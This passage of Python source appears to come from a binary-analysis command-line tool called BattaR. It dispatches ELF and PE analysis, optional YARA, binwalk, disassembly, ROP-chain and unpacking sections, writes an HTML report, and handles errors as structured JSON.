                    analyze_elf(path, analysis_sections, args, summary)
                elif ftype == "PE":
                    analyze_pe(path, analysis_sections, args, summary)
                else:
                    msg = "unsupported format — only ELF and PE (exe) are supported"
                    print(f"{C.RED}[!] Unsupported format — this tool only supports ELF and PE (exe).{C.RESET}")
                    raise UnsupportedFormatError(msg)

                if getattr(args, "yara_rules", None):
                    show_yara(path, args.yara_rules, args)
                if getattr(args, "extract_embedded", None):
                    show_binwalk(path, args.extract_embedded, args)

                cfg_sections = {"disasm", "xrefs", "callgraph"}
                selected_cfg = sections & cfg_sections
                if selected_cfg:
                    # Stable output order: disasm -> xrefs -> callgraph.
                    if "disasm" in selected_cfg:
                        show_disasm(path, ftype, args)
                    if "xrefs" in selected_cfg:
                        show_xrefs(path, ftype, args)
                    if "callgraph" in selected_cfg:
                        show_callgraph(path, ftype, args)

                if "format-string" in sections:
                    show_format_string(ftype, path, args)

                if "rop-chain" in sections:
                    if ftype == "ELF":
                        show_rop_chain(path, args)
                    else:
                        render_rop_chain({
                            "available": False,
                            "reason": "ROP chain builder currently supports ELF targets only",
                            "missing": [],
                            "caveats": [],
                        }, args)

                # ── Item: static-only unpacking (copy; never original; no execution)
                unpack_result = None
                if "unpack" in sections:
                    from battar.analysis.unpacking import unpack_result as _unpack_result

                    unpack_result = _unpack_result(path, summary, format=ftype)
                    render_unpack(unpack_result)

                render_plugins(
                    {"path": path, "format": ftype, "summary": summary, "sections": sorted(sections)},
                    sections,
                )

                show_summary(summary)
                typed_result = summary_to_analysis_result(path, summary, sections=sections)

                if getattr(args, "report", None):
                    report_format, report_output = args.report
                    if str(report_format).lower() != "html":  # parse_args checks CLI; keep library calls safe
                        raise ValueError("--report currently supports only 'html'; usage: --report html OUT.html")
                    output_path = Path(report_output)
                    from battar.reporting.html_report import render_html_report

                    rendered_html = render_html_report(
                        typed_result,
                        title=f"BattaR Analysis Report — {os.path.basename(path)}",
                    )
                    output_path.write_text(rendered_html, encoding="utf-8")
                    if not args.json:
                        note(f"Self-contained HTML report written to {output_path}; no external assets; nothing shared or uploaded")

                print(f"\n{C.GREEN}[+] Recon completed.{C.RESET}\n")
        except UnsupportedFormatError as e:
            exit_code = 1
            error = {"error": str(e), "error_type": "unsupported_format", "error_code": "UNSUPPORTED_FORMAT"}
        except MalformedBinaryError as e:
            exit_code = 1
            error = {"error": str(e), "error_type": "malformed_binary", "error_code": "MALFORMED_BINARY"}
        except MissingDependencyError as e:
            exit_code = 1
            error = {"error": str(e), "error_type": "missing_dependency", "error_code": "MISSING_DEPENDENCY"}
        except BattaRError as e:
            exit_code = 1
            error = {"error": str(e), "error_type": "analysis_failed", "error_code": type(e).__name__}
        except SystemExit as e:
            # argparse uses SystemExit(2) before this point; anything here keeps its code,
            # but is no longer re-labelled "unsupported format".
            exit_code = e.code
            error = {"error": f"analysis aborted (exit {e.code})", "error_type": "system_exit", "error_code": "SYSTEM_EXIT"}
        except Exception as e:  # noqa: BLE001 - never silently swallow; surface as structured error
            exit_code = 1
            error = {"error": str(e), "error_type": "internal_error", "error_code": type(e).__name__}
        except BaseException:
            # Crash mid-run (KeyboardInterrupt, SystemExit hard, ...): output
            # captured so far must not vanish; re-raise, teardown in `finally`.
            try:
                _replay_captured()
            except Exception:
                pass
            raise

        if args.json:
            if exit_code:
                print(json.dumps(error, indent=2))
            else:
                document = build_legacy_json_from_result(typed_result)
                if any(section == "unpack" for section in sections):
                    document["unpack"] = unpack_result
                print(json.dumps(document, indent=2))
        else:
            _replay_captured()

        if exit_code:
            sys.exit(exit_code)
    finally:
        try:
            spool.close()
        except Exception:
            pass
        anim.stop()


if __name__ == "__main__":
    main()
